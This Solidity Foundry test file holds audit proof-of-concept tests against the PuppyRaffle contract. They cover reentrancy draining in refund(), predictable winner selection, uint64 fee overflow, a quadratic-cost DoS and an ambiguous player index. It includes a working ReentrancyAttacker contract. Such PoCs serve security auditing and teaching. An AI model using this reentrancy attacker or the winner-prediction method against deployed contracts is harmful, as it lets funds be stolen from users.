// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract PuppyRaffleAuditPoCs is Test {
    PuppyRaffle raffle;
    address feeAddr = address(0xFEE);
    uint256 entranceFee = 1e18;
    uint256 duration = 1 days;

    address[] fourPlayers;

    function setUp() public {
        raffle = new PuppyRaffle(entranceFee, feeAddr, duration);
        fourPlayers = new address[](4);
        fourPlayers[0] = address(0xA1);
        fourPlayers[1] = address(0xA2);
        fourPlayers[2] = address(0xA3);
        fourPlayers[3] = address(0xA4);
    }

    /*//////////////////////////////////////////////////////////////
        H-01 — Reentrancy in refund() drains contract
    //////////////////////////////////////////////////////////////*/

    function test_H01_reentrancy_drains_contract() public {
        // 4 honest players join
        vm.deal(fourPlayers[0], entranceFee); vm.prank(fourPlayers[0]);
        address[] memory p = new address[](1); p[0] = fourPlayers[0];
        raffle.enterRaffle{value: entranceFee}(p);

        vm.deal(fourPlayers[1], entranceFee); vm.prank(fourPlayers[1]);
        p[0] = fourPlayers[1]; raffle.enterRaffle{value: entranceFee}(p);

        vm.deal(fourPlayers[2], entranceFee); vm.prank(fourPlayers[2]);
        p[0] = fourPlayers[2]; raffle.enterRaffle{value: entranceFee}(p);

        vm.deal(fourPlayers[3], entranceFee); vm.prank(fourPlayers[3]);
        p[0] = fourPlayers[3]; raffle.enterRaffle{value: entranceFee}(p);

        assertEq(address(raffle).balance, 4 * entranceFee);

        // Attacker enters with 1 ticket
        ReentrancyAttacker att = new ReentrancyAttacker(raffle, entranceFee);
        vm.deal(address(att), entranceFee);
        att.enter();

        uint256 before = address(raffle).balance;
        att.attack();
        uint256 afterBal = address(raffle).balance;

        // Contract drained: no funds left for the other 4 honest players
        assertEq(afterBal, 0);
        assertGt(address(att).balance, entranceFee, "attacker should have profit");
        console.log("Drained:", before - afterBal);
        console.log("Attacker profit:", address(att).balance - entranceFee);
    }

    /*//////////////////////////////////////////////////////////////
        H-02 — selectWinner() randomness is fully predictable
    //////////////////////////////////////////////////////////////*/

    function test_H02_predictable_winner() public {
        // 4 unique addresses
        address[] memory ps = new address[](4);
        ps[0] = address(0xB1); ps[1] = address(0xB2);
        ps[2] = address(0xB3); ps[3] = address(0xB4);
        vm.deal(address(this), 4 * entranceFee);
        raffle.enterRaffle{value: 4 * entranceFee}(ps);

        vm.warp(block.timestamp + duration + 1);

        // Off-chain prediction: caller (msg.sender) controls the seed
        address attacker = address(0xDEAD);
        uint256 predictedIndex =
            uint256(keccak256(abi.encodePacked(attacker, block.timestamp, block.difficulty))) % 4;
        address predictedWinner = ps[predictedIndex];

        vm.prank(attacker);
        raffle.selectWinner();

        assertEq(raffle.previousWinner(), predictedWinner, "predicted winner should match actual");
        console.log("Predicted/actual winner index:", predictedIndex);
    }

    /*//////////////////////////////////////////////////////////////
        H-03 — uint64 totalFees overflow loses protocol revenue
    //////////////////////////////////////////////////////////////*/

    function test_H03_totalFees_overflow_truncation() public {
        // type(uint64).max = 18446744073709551615 wei ≈ 18.44 ETH
        // With 20% fee, total entrance must exceed 92.23 ETH to overflow
        // Simulate by injecting a large fee directly via a high-throughput round:
        uint256 numPlayers = 100;
        address[] memory ps = new address[](numPlayers);
        for (uint256 i; i < numPlayers; i++) ps[i] = address(uint160(0x1000 + i));

        uint256 bigFee = 1 ether; // total = 100 ETH, 20% fee = 20 ETH > 18.44 ETH cap
        PuppyRaffle big = new PuppyRaffle(bigFee, feeAddr, duration);

        vm.deal(address(this), numPlayers * bigFee);
        big.enterRaffle{value: numPlayers * bigFee}(ps);
        vm.warp(block.timestamp + duration + 1);
        big.selectWinner();

        // Real fee should be 20 ETH; uint64 caps near 18.44 ETH -> truncated
        uint256 expectedFee = (numPlayers * bigFee) * 20 / 100;
        uint256 storedFee = uint256(big.totalFees());
        assertLt(storedFee, expectedFee, "fee should be truncated by uint64 overflow");
        console.log("Expected fee:", expectedFee);
        console.log("Stored fee  :", storedFee);
        console.log("LOST        :", expectedFee - storedFee);
    }

    /*//////////////////////////////////////////////////////////////
        M-01 — enterRaffle() O(n^2) duplicate check = DoS
    //////////////////////////////////////////////////////////////*/

    function test_M01_DoS_via_quadratic_duplicate_check() public {
        // First batch (small) - cheap
        address[] memory small = new address[](5);
        for (uint256 i; i < 5; i++) small[i] = address(uint160(0x100 + i));
        vm.deal(address(this), 5 * entranceFee);
        uint256 g0 = gasleft();
        raffle.enterRaffle{value: 5 * entranceFee}(small);
        uint256 cost1 = g0 - gasleft();

        // Second batch (after 100 players already in)
        address[] memory bulk = new address[](100);
        for (uint256 i; i < 100; i++) bulk[i] = address(uint160(0x200 + i));
        vm.deal(address(this), 100 * entranceFee);
        raffle.enterRaffle{value: 100 * entranceFee}(bulk);

        // Now a single new player has to pay for n^2 comparison
        address[] memory one = new address[](1);
        one[0] = address(0xCAFE);
        vm.deal(address(0xCAFE), entranceFee);
        uint256 g1 = gasleft();
        vm.prank(address(0xCAFE));
        raffle.enterRaffle{value: entranceFee}(one);
        uint256 cost2 = g1 - gasleft();

        console.log("Gas for 1 entry @ 5 players  :", cost1);
        console.log("Gas for 1 entry @ 105 players:", cost2);
        assertGt(cost2, cost1 * 5, "later entries should be drastically more expensive");
    }

    /*//////////////////////////////////////////////////////////////
        M-02 — getActivePlayerIndex() returns 0 for missing players,
        ambiguous with player[0] - forces incorrect refund decisions
    //////////////////////////////////////////////////////////////*/

    function test_M02_active_index_returns_zero_for_nonexistent_player() public {
        vm.deal(address(this), 4 * entranceFee);
        raffle.enterRaffle{value: 4 * entranceFee}(fourPlayers);

        // fourPlayers[0] is at index 0
        uint256 idx0 = raffle.getActivePlayerIndex(fourPlayers[0]);
        assertEq(idx0, 0);

        // A non-player ALSO returns 0 -> indistinguishable
        uint256 idxGhost = raffle.getActivePlayerIndex(address(0xDEAD));
        assertEq(idxGhost, 0);

        console.log("Player[0] index : ", idx0);
        console.log("Ghost index     : ", idxGhost);
        console.log("Both return 0 -> caller cannot distinguish");
    }
}

contract ReentrancyAttacker {
    PuppyRaffle public raffle;
    uint256 public fee;
    uint256 public myIndex;

    constructor(PuppyRaffle _r, uint256 _fee) {
        raffle = _r;
        fee = _fee;
    }

    function enter() external {
        address[] memory ps = new address[](1);
        ps[0] = address(this);
        raffle.enterRaffle{value: fee}(ps);
        myIndex = raffle.getActivePlayerIndex(address(this));
    }

    function attack() external {
        raffle.refund(myIndex);
    }

    receive() external payable {
        if (address(raffle).balance >= fee) {
            raffle.refund(myIndex);
        }
    }
}
